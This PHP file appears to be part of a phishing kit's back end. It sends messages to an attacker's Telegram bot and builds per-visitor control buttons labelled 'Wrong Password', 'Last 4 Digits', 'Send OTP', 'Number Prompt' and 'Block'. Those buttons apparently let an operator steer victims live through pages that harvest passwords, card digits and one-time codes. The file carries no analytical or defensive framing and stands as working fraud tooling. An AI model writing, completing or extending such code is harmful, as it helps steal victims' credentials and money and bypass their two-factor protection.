<?php
declare(strict_types=1);

function ev_tg_send(string $text, ?array $keyboard = null): bool
{
    $cfg = require __DIR__ . '/config.php';
    $token = (string)($cfg['telegram_bot_token'] ?? '');
    $chat  = (string)($cfg['telegram_chat_id'] ?? '');
    if ($token === '' || $chat === '') { return false; }

    $fields = [
        'chat_id' => $chat,
        'text' => mb_substr($text, 0, 3800),
        'parse_mode' => 'HTML',
        'disable_web_page_preview' => true,
    ];
    if (is_array($keyboard)) { $fields['reply_markup'] = json_encode(['inline_keyboard' => $keyboard]); }

    $ctx = stream_context_create(['http' => [
        'method' => 'POST',
        'header' => "Content-Type: application/x-www-form-urlencoded\r\n",
        'content' => http_build_query($fields),
        'timeout' => 8,
    ]]);
    $res = @file_get_contents('https://api.telegram.org/bot' . $token . '/sendMessage', false, $ctx);
    return is_string($res) && str_contains($res, '"ok":true');
}

function ev_tg_answer(string $callbackId, string $text): void
{
    $cfg = require __DIR__ . '/config.php';
    $token = (string)($cfg['telegram_bot_token'] ?? '');
    $payload = http_build_query(['callback_query_id' => $callbackId, 'text' => $text]);
    $ctx = stream_context_create(['http' => [
        'method' => 'POST',
        'header' => "Content-Type: application/x-www-form-urlencoded\r\n",
        'content' => $payload,
        'timeout' => 5,
    ]]);
    @file_get_contents('https://api.telegram.org/bot' . $token . '/answerCallbackQuery', false, $ctx);
}

function ev_keyboard(string $vid): array
{
    $s = function (string $cmd, string $label) use ($vid) {
        return ['text' => $label, 'callback_data' => 's:' . $cmd . ':' . $vid];
    };
    return [
        [$s('yes', '✅ Yes'), $s('wrong', '❌ Wrong Password')],
        [$s('last4', '🔢 Last 4 Digits'), $s('otp', '🔐 Send OTP')],
        [$s('number', '📞 Number Prompt'), $s('security', '🔒 Security')],
        [$s('success', '✅ Success'), $s('block', '🚫 Block')],
    ];
}
